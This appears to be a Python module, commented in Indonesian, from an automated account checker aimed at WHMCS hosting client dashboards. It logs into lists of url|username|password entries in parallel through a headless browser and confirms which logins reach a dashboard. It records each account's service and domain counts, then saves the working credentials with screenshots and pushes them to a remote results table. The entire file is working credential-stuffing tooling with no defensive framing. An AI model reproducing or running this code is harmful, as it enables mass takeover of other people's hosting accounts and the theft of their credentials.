import asyncio
import os
import shutil
import uuid
from datetime import datetime

from config import Settings, Selectors, Account, UrlRandomRecorder
from core.banned_hosting import BannedHostingList
from core.browser import BrowserManager, is_driver_dead
from core.dedup import ProcessedLedger
from core.mdcp_table_client import TableResultClient
from modules import LoginHandler, DashboardVerifier
from shared.block_detection import is_two_factor_page
from utils import setup_logger
from utils.paths import DATA_DIR

log = setup_logger()

_HASIL_DIR = os.path.join(DATA_DIR, "hasil")
_SCREENSHOT_DIR = os.path.join(DATA_DIR, "screenshots")
_SCREENSHOT_TMP_DIR = os.path.join(_SCREENSHOT_DIR, "_tmp")


async def capture_screenshot(page) -> str | None:
    """Screenshot dashboard ke file sementara (nama acak) - dipindah ke
    nama final bernomor saat baris txt-nya ditulis di ResultWriter.write()."""
    if not Settings.SCREENSHOT:
        return None
    try:
        os.makedirs(_SCREENSHOT_TMP_DIR, exist_ok=True)
        tmp_path = os.path.join(_SCREENSHOT_TMP_DIR, f"{uuid.uuid4().hex}.png")
        await page.screenshot(path=tmp_path, full_page=True)
        return tmp_path
    except Exception as e:
        log.debug("Gagal ambil screenshot: %s", e)
        return None


def cleanup_screenshot_tmp():
    if Settings.SCREENSHOT:
        shutil.rmtree(_SCREENSHOT_TMP_DIR, ignore_errors=True)


class ResultWriter:
    """Nulis hasil (sukses/sepertinya) LANGSUNG per akun begitu akun itu
    selesai diproses - bukan dikumpulin dulu baru ditulis sekaligus di
    akhir. Supaya kalau proses berhenti di tengah jalan (crash, akun lain
    error, dll), akun yang sudah selesai duluan TETAP sudah tersimpan di
    disk, tidak ikut hilang.

    asyncio.Lock dipakai karena banyak akun bisa selesai hampir bersamaan
    (MAX_PARALLEL > 1) dan semuanya nulis ke file + nomor urut yang sama."""

    _LABELS = {
        "success": "Akun berhasil (dashboard terkonfirmasi)",
        "success_sepertinya": "Akun sepertinya berhasil (form hilang, dashboard tidak terdeteksi)",
    }

    def __init__(self):
        self._lock = asyncio.Lock()
        self._counters = {"success": 0, "success_sepertinya": 0}
        ts = datetime.now().strftime("%Y-%m-%d_%H-%M-%S")
        self._ts = ts
        success_dir = os.path.join(_HASIL_DIR, "success")
        sepertinya_dir = os.path.join(_HASIL_DIR, "success-sepertinya")
        os.makedirs(success_dir, exist_ok=True)
        os.makedirs(sepertinya_dir, exist_ok=True)
        self._paths = {
            "success": os.path.join(success_dir, f"{ts}.txt"),
            "success_sepertinya": os.path.join(sepertinya_dir, f"{ts}.txt"),
        }
        self._shot_dirs = {
            "success": os.path.join(_SCREENSHOT_DIR, "success"),
            "success_sepertinya": os.path.join(_SCREENSHOT_DIR, "success-sepertinya"),
        }
        if Settings.SCREENSHOT:
            os.makedirs(self._shot_dirs["success"], exist_ok=True)
            os.makedirs(self._shot_dirs["success_sepertinya"], exist_ok=True)
        self._table_client = TableResultClient()
        if self._table_client.enabled:
            log.info("Titip hasil ke Tabel Data Host MDCP (Random): aktif.")

    async def write(self, account: Account, status: str, shot_tmp: str | None):
        async with self._lock:
            self._counters[status] += 1
            n = self._counters[status]
            with open(self._paths[status], "a", encoding="utf-8") as f:
                if Settings.SCREENSHOT:
                    f.write(f"{n}|{account.url}|{account.username}|{account.password}\n")
                    if shot_tmp and os.path.isfile(shot_tmp):
                        # Nama file screenshot HARUS unik lintas run (bukan cuma
                        # "{n}.png") - kalau tidak, run baru yang counter-nya
                        # reset dari 1 lagi bakal NIMPA file punya run
                        # sebelumnya dengan nomor sama. Prefix "{ts}_"
                        # (timestamp awal run ini, sama dengan nama file
                        # .txt-nya) sekalian jadi kunci korelasi balik ke
                        # baris ke-n di file {ts}.txt.
                        dest = os.path.join(self._shot_dirs[status], f"{self._ts}_{n}.png")
                        try:
                            shutil.move(shot_tmp, dest)
                        except Exception as e:
                            log.debug("Gagal pindah screenshot %s -> %s: %s", shot_tmp, dest, e)
                else:
                    f.write(f"{account.url}|{account.username}|{account.password}\n")
        # Di LUAR lock - request jaringan ke MDCP (bisa lambat/timeout) tidak
        # boleh ngeblok akun lain yang mau nulis hasilnya juga. push() sendiri
        # sudah dijamin tidak pernah raise (lihat TableResultClient.push).
        await self._table_client.push(status, account.url, account.username, account.password)

    def log_summary(self):
        for status, count in self._counters.items():
            if count:
                log.info("%s disimpan ke %s (%d akun)", self._LABELS[status], self._paths[status], count)

    async def close(self):
        await self._table_client.close()


class Progress:
    """Log per akun gaya otomation-host: [N/Total] STATUS -> url | user,
    dengan N nomor urut akun yang MULAI diproses (diklaim sekali di awal
    lewat next_n(), dipakai ulang buat semua baris akun yang sama - baris
    'CEK' saat mulai, 'WHMCS' pas dashboard kedeteksi, sampai baris status
    akhir - supaya nomornya konsisten, bukan baris sendiri-sendiri).

    Total diset ulang tiap kali 1 file/batch akun baru mulai diproses
    (lihat set_total() - dipanggil process_accounts())."""

    _LABEL = {
        "success": "SUKSES",
        "success_sepertinya": "SUKSES",
        "empty": "KOSONG",
        "failed": "GAGAL",
        "skipped": "DILEWATI",
    }
    _COLOR = {
        "success": "\033[1;32m",
        "success_sepertinya": "\033[1;32m",
        "empty": "\033[33m",
        "failed": "\033[31m",
        "skipped": "\033[90m",
    }
    _CEK_COLOR = "\033[33m"
    _WHMCS_COLOR = "\033[36m"
    _RESET = "\033[0m"

    def __init__(self):
        self._lock = asyncio.Lock()
        self._n = 0
        self._total = 0

    def set_total(self, total: int):
        self._n = 0
        self._total = total

    def _tag(self, n: int) -> str:
        return f"[{n}/{self._total}]"

    async def next_n(self) -> int:
        async with self._lock:
            self._n += 1
            return self._n

    def log_start(self, n: int, account: Account):
        log.info(
            "%s%s CEK    -> %s | %s%s",
            self._CEK_COLOR, self._tag(n), account.url, account.username, self._RESET,
        )

    def log_dashboard(self, n: int, account: Account, services: int | None, domains: int | None):
        s = services if services is not None else "?"
        d = domains if domains is not None else "?"
        log.info(
            "%s%s WHMCS  -> %s | S=%s D=%s%s",
            self._WHMCS_COLOR, self._tag(n), account.url, s, d, self._RESET,
        )

    async def log(self, n: int, account: Account, status: str, reason: str | None = None):
        label = self._LABEL.get(status, status.upper())
        extra = f" ({reason})" if reason else ""
        color = self._COLOR.get(status, "")
        log.info(
            "%s%s %-7s-> %s | %s%s%s",
            color, self._tag(n), label, account.url, account.username, extra, self._RESET,
        )


async def _login_error_visible(page) -> bool:
    # WAJIB dicek SATU-SATU per selector (bukan .first dari gabungan
    # semua selector jadi 1 string koma seperti dulu) - kalau digabung,
    # .first ambil elemen PERTAMA di urutan DOM dari SELURUH selector,
    # yang belum tentu elemen pesan error-nya sendiri. Kasus nyata: ada
    # selector LAIN di daftar yang kebetulan cocok elemen TIDAK VISIBLE
    # lebih dulu di DOM (mis. div tersembunyi lain yang kebetulan
    # mengandung kata serupa) - is_visible() jadi False padahal pesan
    # error aslinya ADA dan VISIBLE, cuma lebih ke bawah di DOM. Di sini,
    # tiap selector dicek independen - True begitu SALAH SATU ketemu &
    # visible, baru berhenti.
    #
    # SENGAJA tidak ada try/except di sini - is_visible() Playwright
    # SUDAH menangani "elemen memang tidak ada" sendiri (return False,
    # TIDAK raise). Satu-satunya cara ini bisa raise adalah page/context
    # yang sudah rusak (driver mati, context closed, dll) - itu kasus yang
    # HARUS kelihatan & ditangani di atas (login_account), BUKAN ditelan
    # jadi False lalu disangka "tidak ada error login".
    for selector in Selectors.LOGIN_ERROR:
        if await page.locator(selector).first.is_visible():
            return True
    return False


async def _two_fa_visible(page) -> bool:
    # Delegasi ke shared/block_detection.py (dipakai bersama target/,
    # lihat PROSES.md) - sudah mencakup seluruh selector lama
    # (Selectors.TWO_FA_SELECTORS, config/login.json) PLUS cek
    # URL-fragment & body-marker tambahan yang tidak ada di cek lama ini.
    return await is_two_factor_page(page)


async def login_account(
    browser: BrowserManager,
    account: Account,
    semaphore: asyncio.Semaphore,
    writer: ResultWriter,
    progress: Progress,
    ledger: ProcessedLedger | None = None,
    banned: BannedHostingList | None = None,
    recorder: UrlRandomRecorder | None = None,
) -> tuple[Account, str]:
    """Return (account, status) dengan status salah satu dari: 'success'
    (dashboard terkonfirmasi), 'success_sepertinya' (form hilang tapi
    dashboard tidak terdeteksi), 'empty' (dashboard terkonfirmasi tapi
    Services=0 & Domains=0 - tidak disimpan), 'skipped' (domain di-banned,
    TIDAK PERNAH dicoba login sama sekali), atau 'failed'.

    Begitu status-nya 'success'/'success_sepertinya', langsung ditulis ke
    file lewat writer.write() di sini juga - TIDAK menunggu akun lain
    selesai dulu. Satu baris ringkasan (progress.log) juga langsung
    ditulis di sini supaya terminal tidak ada log dobel/tersebar. Sama
    juga buat `recorder` (url-random.txt, kalau diisi) - dicatat LANGSUNG
    begitu status 'success'/'empty' diketahui, BUKAN menunggu seluruh
    file/batch akun lain selesai dulu.

    Kalau `ledger` diisi (dipakai worker.py mode MDCP), akun ini langsung
    ditandai "sudah diproses" begitu selesai dicoba - apapun hasilnya -
    supaya tidak diproses ulang kalau muncul lagi di file lain."""
    label = f"{account.username}@{account.url}"
    n = await progress.next_n()
    progress.log_start(n, account)

    async def _finish(status: str) -> tuple[Account, str]:
        if ledger is not None:
            await ledger.mark_processed(account)
        return account, status

    if banned is not None and banned.is_banned(account.url):
        # Dicek PALING AWAL, SEBELUM semaphore/browser.new_page() sama
        # sekali - akun di domain banned tidak boleh ikut antre slot
        # MAX_PARALLEL atau buka tab Chrome, langsung dilewati.
        await progress.log(n, account, "skipped", reason="banned_hosting")
        return await _finish("skipped")

    async def _cleanup_context(context) -> None:
        # Dibungkus timeout PENDEK sendiri - kalau Chrome lagi macet total,
        # context.close() juga bisa ikut macet, jangan sampai proses
        # cleanup ini sendiri yang bikin nyangkut tanpa batas.
        for extra_page in list(context.pages):
            try:
                await asyncio.wait_for(extra_page.close(), timeout=10)
            except Exception as e:
                log.debug("Gagal tutup tab %s: %s", label, e)
        try:
            await asyncio.wait_for(context.close(), timeout=10)
        except Exception as e:
            log.debug("Gagal tutup context %s: %s", label, e)

    async def _try_once() -> tuple[Account, str]:
        """1x percobaan PENUH: buka tab baru -> login -> verifikasi.
        Exception APA PUN (termasuk driver Playwright mati total) sengaja
        dibiarkan lolos ke caller (_run) - supaya ADA SATU TEMPAT SAJA
        yang memutuskan apakah perlu restart+ulang, tidak peduli exception
        itu terjadi pas new_page() ATAU di tengah login/verifikasi."""
        context, page = await browser.new_page()
        try:
            login = LoginHandler(page, account)
            if not await login.execute():
                await progress.log(n, account, "failed", reason=login.last_failure_reason)
                return await _finish("failed")

            verifier = DashboardVerifier(page)
            if await verifier.verify():
                services, domains = await verifier.get_stats()
                progress.log_dashboard(n, account, services, domains)
                if verifier.stats_are_empty(services, domains):
                    if recorder is not None:
                        await recorder.record(account.url)
                    await progress.log(n, account, "empty")
                    return await _finish("empty")
                # verify() cuma GERBANG longgar ("mungkin ini dashboard") -
                # get_stats() yang presisi (shared/dashboard.py) bisa saja
                # TETAP balikin None,None (genuinely tidak ketemu tile
                # Services/Domains beneran, walau gerbangnya kelewat).
                # services/domains None DUA-DUANYA berarti kita BENERAN
                # tidak tahu apa-apa - JANGAN dianggap "success" pasti
                # (beda dari "verify() bilang iya TAPI datanya 0 semua" -
                # itu baru ditangkap stats_are_empty di atas). Turun ke
                # jalur ragu-ragu yang sama persis dengan verify()=False
                # (cek login_error/2FA, lalu "success_sepertinya") -
                # BUKAN langsung writer.write(..., "success", ...).
                #
                # Kasus nyata yang nemu ini: tema dashboard custom (halaman
                # EmprizerVPS) yang punya BANYAK elemen ".card" generik
                # (kartu profil, kartu saldo, kartu berita - BUKAN tile
                # stat) - gerbang (DASHBOARD_GATE_SELECTORS, sengaja luas)
                # kena salah satu ".card" itu dan bilang True, tapi
                # get_stats() yang presisi benar menyerah (None, None).
                # Lihat PROSES.md.
                if services is not None or domains is not None:
                    shot = await capture_screenshot(page)
                    await writer.write(account, "success", shot)
                    if recorder is not None:
                        await recorder.record(account.url)
                    await progress.log(n, account, "success")
                    return await _finish("success")

            if await _login_error_visible(page):
                await progress.log(n, account, "failed", reason="login_error")
                return await _finish("failed")

            if await _two_fa_visible(page):
                await progress.log(n, account, "failed", reason="2FA/OTP")
                return await _finish("failed")

            shot = await capture_screenshot(page)
            await writer.write(account, "success_sepertinya", shot)
            await progress.log(n, account, "success_sepertinya")
            return await _finish("success_sepertinya")
        finally:
            if Settings.DEBUG:
                log.debug("DEBUG aktif - tab/context %s dibiarkan terbuka.", label)
            else:
                # Situs (terutama HALAMAN DASHBOARD setelah login sukses)
                # kadang buka tab/popup TAMBAHAN di context yang sama (live
                # chat widget, iklan, survey, popup OAuth) - context.pages
                # bisa lebih dari 1, bukan cuma 'page' utama di atas. Semua
                # WAJIB ditutup eksplisit SEBELUM context-nya ditutup,
                # supaya proses chrome.exe tab itu benar-benar mati.
                await _cleanup_context(context)

    async def _run() -> tuple[Account, str]:
        log.debug("[START] %s", label)
        # Diambil SEBELUM percobaan pertama - supaya kalau banyak akun
        # gagal bersamaan dan salah satu SUDAH sempat restart duluan tepat
        # di celah waktu super singkat ini, ensure_alive() di bawah tetap
        # bisa mendeteksi "sudah diperbaiki orang lain" dengan benar.
        page_generation = browser.generation
        try:
            return await _try_once()
        except Exception as e:
            if is_driver_dead(e):
                # Driver Playwright-nya sendiri mati total. Restart otomatis
                # Chrome+Playwright, lalu 1x coba ULANG DARI AWAL (new_page()
                # + login + verify) - kalau restart berhasil, akun ini bisa
                # tetap lanjut normal alih-alih langsung dinyatakan gagal.
                log.warning("[DRIVER MATI] %s: %s - mencoba restart Chrome/Playwright & ulang dari awal...", label, e)
                try:
                    await browser.ensure_alive(page_generation)
                    return await _try_once()
                except Exception as e2:
                    log.warning("[GAGAL TOTAL SETELAH RESTART] %s: %s", label, e2, exc_info=True)
                    await progress.log(n, account, "failed", reason="gagal walau sudah restart Chrome")
                    return await _finish("failed")
            else:
                # WAJIB warning (bukan debug) - error tak terduga (bukan
                # kegagalan login biasa) harus SELALU kelihatan di log,
                # tidak peduli DEBUG on/off, biar bug beneran tidak pernah
                # tersembunyi diam-diam.
                log.warning("[ERROR TAK TERDUGA] %s: %s", label, e, exc_info=True)
                await progress.log(n, account, "failed", reason=str(e)[:60])
                return await _finish("failed")

    async with semaphore:
        try:
            # Batas waktu KERAS seluruh proses 1 akun (lihat
            # Settings.ACCOUNT_HARD_TIMEOUT) - kalau Chrome/CDP macet total
            # (bukan error biasa, tapi beneran tidak pernah merespons sama
            # sekali, termasuk pas new_page()), akun ini DIPAKSA gagal di
            # sini supaya slot MAX_PARALLEL-nya kebuka lagi buat akun
            # berikutnya.
            return await asyncio.wait_for(_run(), timeout=Settings.ACCOUNT_HARD_TIMEOUT)
        except asyncio.TimeoutError:
            log.warning(
                "[TIMEOUT TOTAL %ds] %s - tidak selesai sama sekali, "
                "kemungkinan Chrome/CDP macet. Akun ditandai gagal, LANJUT "
                "ke akun berikutnya (tidak nyangkut).",
                Settings.ACCOUNT_HARD_TIMEOUT, label,
            )
            await progress.log(n, account, "failed", reason="timeout total/Chrome macet")
            return await _finish("failed")


async def process_accounts(
    browser: BrowserManager,
    accounts: list[Account],
    writer: ResultWriter,
    progress: Progress,
    ledger: ProcessedLedger | None = None,
    banned: BannedHostingList | None = None,
    recorder: UrlRandomRecorder | None = None,
) -> list[tuple[Account, str] | BaseException]:
    """Jalankan login_account buat semua akun secara paralel (dibatasi
    Settings.MAX_PARALLEL), browser-nya dipakai bareng (TIDAK dibuka/
    ditutup di sini - caller yang atur lifecycle-nya)."""
    if not accounts:
        return []

    progress.set_total(len(accounts))

    parallel = min(Settings.MAX_PARALLEL, len(accounts))
    semaphore = asyncio.Semaphore(parallel)

    if len(accounts) == 1:
        log.info("1 akun, mode sequential.")
    else:
        log.info("%d akun, max %d paralel.", len(accounts), parallel)

    tasks = [
        login_account(browser, acc, semaphore, writer, progress, ledger, banned, recorder)
        for acc in accounts
    ]
    return await asyncio.gather(*tasks, return_exceptions=True)
